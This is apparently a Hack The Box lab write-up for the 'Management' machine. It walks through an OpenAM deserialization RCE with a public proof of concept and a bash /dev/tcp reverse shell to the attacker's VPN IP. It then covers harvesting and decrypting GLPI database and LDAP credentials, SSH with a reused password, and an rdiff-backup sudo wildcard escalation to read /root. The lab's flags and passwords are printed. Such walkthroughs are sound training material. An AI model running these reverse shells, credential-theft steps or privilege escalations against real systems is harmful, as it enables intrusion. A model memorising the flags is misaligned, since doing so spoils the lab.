# HTB — Management (10.129.73.3) Walkthrough

> Target: `10.129.73.3`  
> Machine: **Management** (Linux, Easy)  
> Goal: obtain `user.txt` and `root.txt`

## Flags found

```text
user.txt: 080d570cb8d5601d5c0dc9d3a268e849
root.txt: b87aff35796013b5264a72d84b9b4445
```

---

## 0. Prerequisites

You need:

- HTB VPN connection (`tun0` up)
- `nmap`, `curl`, `git`, `python3`, `javac`
- `netcat`
- `mysql` client
- `php`
- `sshpass` (optional, for non-interactive SSH tests)

Get your VPN IP first:

```bash
ip -4 addr show tun0
```

For this walkthrough I used:

```text
Attacker IP: 10.10.14.76
Target IP:   10.129.73.3
```

Replace `10.10.14.76` with **your own `tun0` IP** wherever it appears.

If `javac` is missing:

```bash
sudo apt update
sudo apt install -y openjdk-21-jdk
java -version
javac -version
```

---

## 1. Nmap

```bash
nmap -Pn -sCV -A -p22,80,443 10.129.73.3
```

Expected result:

```text
22/tcp  open  ssh   OpenSSH 9.6p1 Ubuntu
80/tcp  open  http  nginx 1.24.0 (Ubuntu)
443/tcp open  ssl/http nginx 1.24.0 (Ubuntu)
```

The TLS certificate shows:

```text
Common Name: management.htb
SAN: management.htb, *.management.htb
```

So there is a `*.management.htb` wildcard, which means we should look for subdomains.

---

## 2. Add host entries

```bash
echo "10.129.73.3 management.htb sso.management.htb" | sudo tee -a /etc/hosts
```

Verify:

```bash
getent hosts management.htb sso.management.htb
```

---

## 3. Web enumeration

Browse to:

```text
https://management.htb/
```

The site is a managed IT services company. The “Client login” link points to:

```text
https://sso.management.htb/
```

You can also discover the subdomain by checking the wildcard certificate and using virtual-host fuzzing, but for this box the `sso` host is the intended path.

Check the SSO service:

```bash
curl -sk -I https://sso.management.htb/openam/XUI/
```

It responds with an OpenAM login page. The OpenAM version is vulnerable to:

```text
CVE-2026-33439
OpenAM <= 16.0.5
Pre-auth RCE via jato.clientSession deserialization
```

---

## 4. Exploit OpenAM (initial foothold as `openam`)

Clone the public PoC:

```bash
git clone https://github.com/TheMalwareGuardian/CVE-2026-33439.git
cd "CVE-2026-33439/02 Exploit"
```

The exploit requires the JAR files in `Jars/`, which are already included in the repository.

### 4.1 Test that the target is vulnerable

```bash
python3 Exploit_CVE_2026_33439.py \
  --url https://sso.management.htb/openam \
  --command 'id' \
  --jars Jars/
```

You should see all three JATO endpoints returning HTTP 200:

```text
/ui/PWResetUserValidation
/ui/PWResetQuestion
/ui/Login
```

Command output is **not** returned in the HTTP response, so the next step is an out-of-band check.

### 4.2 Start a listener

In a second terminal:

```bash
nc -lvnp 4444
```

### 4.3 Send a reverse shell

In the exploit terminal:

```bash
python3 Exploit_CVE_2026_33439.py \
  --url https://sso.management.htb/openam \
  --command 'bash -i >& /dev/tcp/10.10.14.76/4444 0>&1' \
  --jars Jars/
```

Replace `10.10.14.76` with your own `tun0` IP.

You should receive:

```text
connect to [10.10.14.76] from (UNKNOWN) [10.129.73.3]
openam@management:/$
```

Confirm:

```bash
id
hostname
```

Expected:

```text
uid=996(openam) gid=987(openam) groups=987(openam)
management
```

---

## 5. Enumerate as `openam`

Check the home directories:

```bash
ls -la /home
```

You will see:

```text
owen
```

Now look at the GLPI configuration:

```bash
cat /opt/glpi/config/config_db.php
```

It contains:

```php
public $dbhost = '127.0.0.1';
public $dbuser = 'glpi';
public $dbpassword = '8rhu0L6Pw4Y7';
public $dbdefault = 'glpidb';
```

So we have local MySQL credentials:

```text
glpi : 8rhu0L6Pw4Y7
Database: glpidb
```

---

## 6. Dump the GLPI LDAP configuration

On the target:

```bash
mysql -u glpi -p'8rhu0L6Pw4Y7' -h 127.0.0.1 glpidb \
  -e 'SELECT id,name,host,rootdn,rootdn_passwd FROM glpi_authldaps\G'
```

Output:

```text
*************************** 1. row ***************************
           id: 1
         name: Management Directory
         host: sso.management.htb
       rootdn: cn=svc-glpi,ou=services,dc=management,dc=htb
rootdn_passwd: avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==
```

The password is encrypted. GLPI can decrypt it locally because the key is in:

```text
/opt/glpi/config/glpicrypt.key
```

---

## 7. Decrypt the LDAP password with GLPI

Create `/tmp/kd.php` on the target:

```php
<?php
define("GLPI_CONFIG_DIR", "/opt/glpi/config");
require "/opt/glpi/vendor/autoload.php";
require "/opt/glpi/src/GLPIKey.php";

$enc = "avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==";

$glpikey = new GLPIKey();
$pass = $glpikey->decrypt($enc);

echo "\n[+] GLPI LDAP bind password decrypted\n";
echo " passwd : $pass\n\n";
```

Run it:

```bash
php /tmp/kd.php
```

Output:

```text
[+] GLPI LDAP bind password decrypted
 passwd : WpczC40GhTbk
```

The password is reused for the local user `owen`.

---

## 8. SSH as `owen` and get `user.txt`

```bash
ssh owen@management.htb
```

Password:

```text
WpczC40GhTbk
```

Then:

```bash
id
cat ~/user.txt
```

Expected:

```text
uid=1000(owen) gid=1000(owen) groups=1000(owen)
080d570cb8d5601d5c0dc9d3a268e849
```

Non-interactive version:

```bash
sshpass -p 'WpczC40GhTbk' ssh \
  -o StrictHostKeyChecking=no \
  owen@management.htb \
  'id; cat ~/user.txt'
```

---

## 9. Check sudo permissions

As `owen`:

```bash
sudo -l
```

Output:

```text
User owen may run the following commands on management:
    (root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
```

This is the privilege-escalation path. The sudo rule allows extra arguments because of the trailing `*`.

---

## 10. Exploit `rdiff-backup`

The idea is to define a custom `--remote-schema` that runs `rdiff-backup` as root, then add another `--restrict-path` pointing at `/root`. The later path overrides the intended `/opt/backup` restriction.

Run as `owen`:

```bash
rm -rf /tmp/rootbak

rdiff-backup \
  --remote-schema 'sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path %s' \
  backup /::/root /tmp/rootbak

cat /tmp/rootbak/root.txt
```

Expected:

```text
b87aff35796013b5264a72d84b9b4445
```

The deprecated-CLI warnings are normal.

---

## 11. Full command sequence (copy/paste style)

From your Kali box:

```bash
# 1. Recon
nmap -Pn -sCV -A -p22,80,443 10.129.73.3

# 2. Hosts
echo "10.129.73.3 management.htb sso.management.htb" | sudo tee -a /etc/hosts

# 3. Exploit
git clone https://github.com/TheMalwareGuardian/CVE-2026-33439.git
cd "CVE-2026-33439/02 Exploit"

# 4. Listener in another terminal
# nc -lvnp 4444

# 5. Reverse shell (replace with your tun0 IP)
python3 Exploit_CVE_2026_33439.py \
  --url https://sso.management.htb/openam \
  --command 'bash -i >& /dev/tcp/10.10.14.76/4444 0>&1' \
  --jars Jars/

# 6. In the openam shell
cat /opt/glpi/config/config_db.php
mysql -u glpi -p'8rhu0L6Pw4Y7' -h 127.0.0.1 glpidb \
  -e 'SELECT id,name,host,rootdn,rootdn_passwd FROM glpi_authldaps\G'

# 7. Create and run /tmp/kd.php with the encrypted password
php /tmp/kd.php
# -> WpczC40GhTbk

# 8. SSH as owen
ssh owen@management.htb
cat ~/user.txt

# 9. Privilege escalation
sudo -l
rm -rf /tmp/rootbak
rdiff-backup \
  --remote-schema 'sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path %s' \
  backup /::/root /tmp/rootbak
cat /tmp/rootbak/root.txt
```

---

## 12. Why each step works

1. **OpenAM 16.0.5** is vulnerable to **CVE-2026-33439**, a pre-authentication Java deserialization bug in the `jato.clientSession` parameter. The PoC builds a `PriorityQueue → Column → TemplatesImpl` gadget chain and executes a command as the `openam` service account.
2. The GLPI configuration file is world-readable and leaks MySQL credentials.
3. The MySQL `glpi_authldaps` table stores the LDAP service-account password encrypted, but the GLPI encryption key is also readable on the same host. Running GLPI’s own `GLPIKey::decrypt()` recovers the plaintext password.
4. The recovered password is reused for the local user `owen`, giving SSH access and `user.txt`.
5. `owen` can run `rdiff-backup` as root with `--restrict-path /opt/backup`, but the trailing wildcard permits extra arguments. Supplying a second `--restrict-path /root` through `--remote-schema` bypasses the intended restriction and copies `/root` to a writable directory, exposing `root.txt`.

---

## Troubleshooting

- **`sso.management.htb` does not resolve** — add it to `/etc/hosts` or use `curl --resolve`.
- **Exploit reports no reachable endpoints** — confirm the URL is `https://sso.management.htb/openam` and that you are using HTTPS.
- **`javac` not found** — install `openjdk-21-jdk`; the PoC needs a JDK, not just a JRE.
- **Reverse shell does not connect** — check your `tun0` IP, make sure the listener is running, and verify the target can reach your VPN IP.
- **`rdiff-backup` command fails** — run it exactly as shown, including the single quotes around `--remote-schema`; the deprecated warning is harmless.
